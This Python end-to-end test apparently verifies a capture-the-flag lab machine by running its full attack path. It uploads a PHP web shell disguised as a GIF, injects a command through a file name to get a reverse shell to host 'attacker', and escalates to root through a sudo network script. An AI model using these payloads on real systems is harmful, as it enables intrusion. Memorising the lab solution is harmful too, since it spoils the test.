#!/usr/bin/env python3
"""External-player E2E for the complete Networked Web -> User -> Root path."""

import base64
import io
import os
import re
import select
import shlex
import socket
import tarfile
import time
from urllib.parse import urlparse

import requests

BASE = os.environ.get("TARGET_URL", "http://networked-target").rstrip("/")
WEB_FLAG = os.environ["EXPECTED_WEB_FLAG"]
USER_FLAG = os.environ["EXPECTED_USER_FLAG"]
ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]


def require(condition, message):
    if not condition:
        raise AssertionError(message)


def send_line(sock, line):
    sock.sendall(line.encode("utf-8") + b"\n")


def read_for(sock, seconds):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        ready, _, _ = select.select([sock], [], [], min(0.25, max(0, end - time.time())))
        if not ready:
            continue
        data = sock.recv(65536)
        if not data:
            break
        chunks.append(data)
    return b"".join(chunks).decode("utf-8", errors="replace")


def expect_text(sock, marker, timeout=12):
    end = time.time() + timeout
    chunks = []
    needle = marker.encode("utf-8")
    while time.time() < end:
        ready, _, _ = select.select([sock], [], [], min(0.25, max(0, end - time.time())))
        if not ready:
            continue
        data = sock.recv(65536)
        if not data:
            break
        chunks.append(data)
        if needle in b"".join(chunks):
            return b"".join(chunks).decode("utf-8", errors="replace")
    joined = b"".join(chunks).decode("utf-8", errors="replace")
    raise AssertionError(f"Timed out waiting for {marker!r}; received: {joined[-3000:]}")


target_host = urlparse(BASE).hostname
ssh_socket = socket.create_connection((target_host, 22), timeout=8)
ssh_banner = ssh_socket.recv(128)
ssh_socket.close()
require(b"OpenSSH_7.4" in ssh_banner, f"Unexpected SSH banner: {ssh_banner!r}")
print("PASS: external reconnaissance confirmed SSH and HTTP services")

session = requests.Session()

home = session.get(BASE + "/", timeout=15)
require(home.status_code == 200 and b"FaceMash" in home.content, "Original homepage did not load")

archive_response = session.get(BASE + "/backup/backup.tar", timeout=15)
require(archive_response.status_code == 200, "Public source archive is not downloadable")
with tarfile.open(fileobj=io.BytesIO(archive_response.content), mode="r:*") as archive:
    names = set(archive.getnames())
require({"index.php", "lib.php", "photos.php", "upload.php"}.issubset(names),
        "Source archive does not contain the original application files")

# Upload a real GIF/PHP polyglot through the normal image upload form.
gif = base64.b64decode("R0lGODlhAQABAAD/ACwAAAAAAQABAAACADs=")
php = b'<?php if(isset($_GET["c"])){passthru(base64_decode($_GET["c"]));} ?>'
payload = gif + php
upload = session.post(
    BASE + "/upload.php",
    data={"submit": "go!"},
    files={"myFile": ("probe.php.gif", payload, "image/gif")},
    timeout=20,
)
require(upload.status_code == 200 and b"file uploaded" in upload.content,
        "The original image upload flow rejected the test image")

gallery = session.get(BASE + "/photos.php", timeout=15)
match = re.search(rb"uploads/([^'\" ]+\.php\.gif)", gallery.content)
require(match is not None, "The gallery did not expose the stored upload")
uploaded_name = match.group(1).decode("ascii")
shell_url = BASE + "/uploads/" + uploaded_name


def run_as_apache(command):
    encoded = base64.b64encode(command.encode("utf-8")).decode("ascii")
    response = session.get(shell_url, params={"c": encoded}, timeout=20)
    require(response.status_code == 200, "Uploaded PHP file did not execute")
    return response.content.decode("latin-1", errors="replace")


web_output = run_as_apache("id -un; cat /var/www/private/web.txt")
require("apache" in web_output, "Uploaded PHP code did not execute as the Apache service account")
require(WEB_FLAG in web_output, "Web Flag was not obtained through the Apache foothold")
print("PASS: source disclosure, image upload, PHP handler mismatch and apache Web Flag")

# The command substitution contains no slash, so it remains a valid filename.
# The guly cron job later interpolates the literal filename into a shell command.
listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
listener.bind(("0.0.0.0", 4444))
listener.listen(1)
listener.settimeout(195)

callback = (
    "x;python -c 'import socket,os;"
    "s=socket.create_connection((\"attacker\",4444));"
    "[os.dup2(s.fileno(),fd) for fd in (0,1,2)];"
    "os.execvp(\"bash\",[\"bash\",\"-i\"])' ;#"
)
create_command = "touch " + shlex.quote("/var/www/html/uploads/" + callback)
run_as_apache(create_command)

print("Waiting for the scheduled guly check_attack.php job (up to 195 seconds)...")
try:
    conn, peer = listener.accept()
except socket.timeout as exc:
    raise AssertionError("The guly cron job did not create the expected callback") from exc
finally:
    listener.close()

with conn:
    conn.settimeout(0.5)
    send_line(conn, "id -un")
    identity = read_for(conn, 3)
    require("guly" in identity, f"Expected a guly shell, received: {identity[-1500:]}")
    send_line(conn, "cat /home/guly/user.txt")
    user_output = read_for(conn, 2)
    require(USER_FLAG in user_output, "User Flag was not obtained from guly's home directory")
    print("PASS: cron filename command injection reached guly and returned the User Flag")

    # Give the reverse shell a real PTY so sudo and the nested root shell use
    # the same terminal semantics as an interactive player session.
    send_line(conn, "python -c 'import pty; pty.spawn(\"bash\")'")
    time.sleep(2)
    read_for(conn, 1)

    send_line(conn, "sudo -n /usr/local/sbin/changename.sh")
    expect_text(conn, "interface NAME:", timeout=12)
    send_line(conn, "0xdf")
    expect_text(conn, "interface PROXY_METHOD:", timeout=8)
    send_line(conn, "a /bin/bash")
    expect_text(conn, "interface BROWSER_ONLY:", timeout=8)
    send_line(conn, "b")
    expect_text(conn, "interface BOOTPROTO:", timeout=8)
    send_line(conn, "c")
    time.sleep(2)

    send_line(conn, "id -u; cat /root/root.txt; exit")
    root_output = read_for(conn, 5)
    require(re.search(r"(?:^|\r?\n)0\r?\n", root_output) is not None,
            f"ifup did not provide a root shell: {root_output[-2000:]}")
    require(ROOT_FLAG in root_output, "Root Flag was not obtained through the sudo/ifup path")

print("PASS: sudo-authorized network script and genuine ifup configuration path reached root")
print("PASS: Networked complete Web -> User -> Root external-player E2E")
